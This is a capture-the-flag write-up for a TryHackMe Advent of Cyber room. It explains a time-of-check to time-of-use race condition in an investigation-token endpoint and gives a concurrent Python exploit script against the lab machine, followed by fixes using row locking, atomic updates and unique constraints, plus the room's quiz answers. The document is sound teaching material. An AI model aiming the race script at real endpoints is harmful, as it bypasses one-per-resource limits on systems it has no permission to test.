# TryHackMe — Last Cookie Standing (Advent of Cyber 2026 · Day 12)

> **Room:** Last Cookie Standing
> **Event:** Advent of Cyber 2026 — Day 12
> **Difficulty:** Easy
> **Category:** Web Application Security / Race Conditions (TOCTOU)
> **Target Endpoint:** `POST /api/reports/12/issue-token`
> **Flag:** `[REDACTED — see TryHackMe room to find it yourself]`

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Scenario & Threat Context](#scenario--threat-context)
3. [Root Cause & Vulnerability Mechanics](#root-cause--vulnerability-mechanics)
4. [Step-by-Step Walkthrough](#step-by-step-walkthrough)
5. [Remediation & Defensive Engineering](#remediation--defensive-engineering)
6. [Room Questions & Answers](#room-questions--answers)
7. [Key Takeaways](#key-takeaways)

---

## Executive Summary

During **Advent of Cyber 2026, Day 12**, the Wareville Incident Review Portal suffered from a **Time-of-Check to Time-of-Use (TOCTOU) race condition** in its investigation token issuance workflow.

An AI-assisted triage engine classifies incoming incident reports and recommends whether a token should be granted, but the backend is solely responsible for enforcing the real business rule: **a report may have at most one valid investigation token.** Because the backend splits validation, token creation, and persistence into separate, non-atomic steps with no locking or uniqueness constraint, sending concurrent `POST` requests to `/api/reports/12/issue-token` slips past the duplicate check and issues multiple valid tokens for the same report.

---

## Scenario & Threat Context

McSkidy flagged suspicious traffic against Wareville's internal web infrastructure, specifically the Incident Review Portal, which reviews suspicious activity reports (e.g., repeated failed logins from unknown IPs during the holiday outage) and lets analysts issue temporary investigation tokens.

Audit logs showed Report #12 with multiple active tokens attached. The GET Bandits didn't tamper with the AI classifier's risk score or forge a token cryptographically — they exploited a **timing flaw** in how the backend handles simultaneous requests.

---

## Root Cause & Vulnerability Mechanics

A race condition occurs when multiple threads, processes, or requests read and modify shared state concurrently, and the outcome depends on the exact interleaving of execution.

The token-issuance endpoint performs three distinct steps:

1. **Check (Time of Check):** Query the report to confirm `token_issued == False`.
2. **Act (Time of Use):** Generate a new token.
3. **Update:** Persist the token and set `token_issued = True`.

**Sequential execution (expected):**

```text
Request 1 ──► Check: No Token ──► Generate Token A ──► Mark Processed ──► 200 OK (Token A)
                                                            │
Request 2 ───────────────────────────────► Check: Already Processed ──► 409 Rejected
```

**Concurrent execution (the race):**

```text
Request 1 ──► Check: No Token ──► Generate Token A ──► Mark Processed ──► 200 OK (Token A)
Request 2 ──► Check: No Token ──► Generate Token B ──► Mark Processed ──► 200 OK (Token B)
Request 3 ──► Check: No Token ──► Generate Token C ──► Mark Processed ──► 200 OK (Token C)
```

All three workers read `token_issued == False` before any of them writes `True`, so each one proceeds as if it were first.

> **Note:** The AI reviewer is advisory only — it outputs a recommendation like "Risk: High, Recommendation: Issue token" but never touches authorization or state integrity. The vulnerability is purely a backend concurrency bug.

---

## Step-by-Step Walkthrough

### Step 1: Environment Setup & Initial Inspection

1. Start the target machine and AttackBox (or connect via TryHackMe OpenVPN).
2. Browse to `http://MACHINE_IP/`.
3. Review the flagged report on the dashboard:
   - **Risk level:** High
   - **Recommendation:** Issue investigation token
   - **Reason:** Multiple failed logins from an unknown IP during the Christmas outage.
   - **Status:** `Token issued: No`

### Step 2: Verifying Sequential Behavior

1. Click **Issue Investigation Token** once — the server generates a token and the UI updates to `Token issued: Yes`.
2. Click it again — the backend correctly rejects the second request.
3. Click **Reset Lab** to restore the report to `Token issued: No`.

This confirms the single-request path works as intended; the flaw only appears under concurrency.

### Step 3: Identifying the Sensitive Endpoint

Open DevTools → Network while clicking the button to capture the request:

```http
POST /api/reports/12/issue-token HTTP/1.1
Host: MACHINE_IP
```

- **Method:** `POST` — mutates state.
- **Path:** targets Report #12 specifically.
- **Response:** JSON with the new token, or an error if the report is already processed.

### Step 4: Exploiting the Race Condition

Fire a burst of concurrent requests to maximize the chance of multiple workers landing inside the check-then-act window. `race_exploit.py`:

```python
import concurrent.futures
import requests

URL = "http://MACHINE_IP/api/reports/12/issue-token"


def issue_token():
    response = requests.post(URL)
    return response.status_code, response.json()


def main():
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
        results = list(executor.map(lambda _: issue_token(), range(10)))

    for idx, (status, body) in enumerate(results, start=1):
        print(f"[Request {idx:02d}] HTTP {status}: {body}")


if __name__ == "__main__":
    main()
```

Run it:

```bash
python3 race_exploit.py
```

A successful run shows more than one `200`/`201` response with distinct tokens, instead of one success and nine rejections.

> **Reliability note:** Python's `requests` library opens a separate TCP connection per thread and client-side timing jitter is real, so the race window isn't always hit on the first try — rerun the script if every request but one gets rejected. For a tighter race, sending requests over a single pre-established connection (e.g., via Burp Suite's Turbo Intruder, or raw sockets with the HTTP headers sent in one write) narrows the timing window far more reliably than threaded `requests`.

### Step 5: Confirming Duplicate Tokens & Capturing the Flag

1. Refresh `http://MACHINE_IP/`.
2. Open the **Token History** table for Report #12.
3. Confirm multiple valid tokens exist simultaneously.
4. The portal reveals the challenge flag once duplicates are present. (Flag withheld here — complete the room to capture it yourself.)

---

## Remediation & Defensive Engineering

The fix in every case is the same principle: **make the check and the state mutation atomic**, so no two workers can interleave between them.

### 1. Database Transactions & Row-Level Locking

Wrap check, creation, and update in a transaction with `SELECT ... FOR UPDATE` so concurrent transactions on the same row block until the first commits:

```python
from django.db import transaction
from rest_framework.response import Response
from rest_framework import status

@transaction.atomic
def issue_investigation_token(request, report_id):
    report = IncidentReport.objects.select_for_update().get(id=report_id)

    if report.token_issued:
        return Response(
            {"error": "Investigation token already issued for this report."},
            status=status.HTTP_409_CONFLICT,
        )

    token = InvestigationToken.objects.create(report=report)
    report.token_issued = True
    report.save(update_fields=["token_issued"])

    return Response({"token": token.value}, status=status.HTTP_201_CREATED)
```

Note: row locks require a database engine that supports them (PostgreSQL, MySQL/InnoDB). SQLite will not enforce this.

### 2. Atomic Conditional Updates

Skip the separate read, and let the database do the check-and-set in one statement:

```sql
UPDATE incident_reports
SET token_issued = TRUE
WHERE id = 12 AND token_issued = FALSE;
```

If the affected row count is `0`, another request already won the race — abort token creation.

### 3. Database Uniqueness Constraints

Enforce the invariant at the schema level as a last line of defense:

```sql
ALTER TABLE investigation_tokens
ADD CONSTRAINT uq_single_token_per_report UNIQUE (report_id);
```

A second concurrent `INSERT` for the same `report_id` fails with a unique-violation error (Postgres: `23505`).

Caveat: a plain unique constraint also blocks legitimate re-issuance after a token is revoked or expires. If the app needs to reissue tokens over time, use a partial/filtered unique index scoped to active tokens instead, e.g. in PostgreSQL:

```sql
CREATE UNIQUE INDEX uq_active_token_per_report
ON investigation_tokens (report_id)
WHERE revoked = FALSE;
```

### 4. Idempotency Keys

For user- or workflow-triggered endpoints, accept an `Idempotency-Key` header (or derive a deterministic key per report) and back it with an atomic cache/DB lock, so a retried or duplicated request returns the original response instead of creating a new side effect.

---

## Room Questions & Answers

| # | Question | Answer |
|---|---|---|
| 1 | What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race condition` |
| 2 | What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Timing` |
| 3 | How many investigation tokens should one report generate? | `One` |
| 4 | What HTTP method is used to issue the token? | `POST` |
| 5 | Is the AI classifier the root cause of this vulnerability (yea/nay)? | `Nay` |
| 6 | What flag is revealed after you generate multiple investigation tokens for the same report? | *Redacted — complete the room to find it* |

---

## Key Takeaways

- **Check-then-act without locking is unsafe under concurrency** — even a simple boolean flag fails when multiple workers read it before any of them writes back.
- **Advisory AI ≠ security enforcement** — AI classifiers can guide triage, but deterministic backend invariants must be enforced through transactions, atomic updates, and constraints, not by trusting the recommendation.
- **Defense in depth wins** — row-level locking (`SELECT ... FOR UPDATE`) plus a database-level `UNIQUE` constraint ensures the business rule holds even under heavy parallel traffic, and idempotency keys protect against retries from the client side too.

---


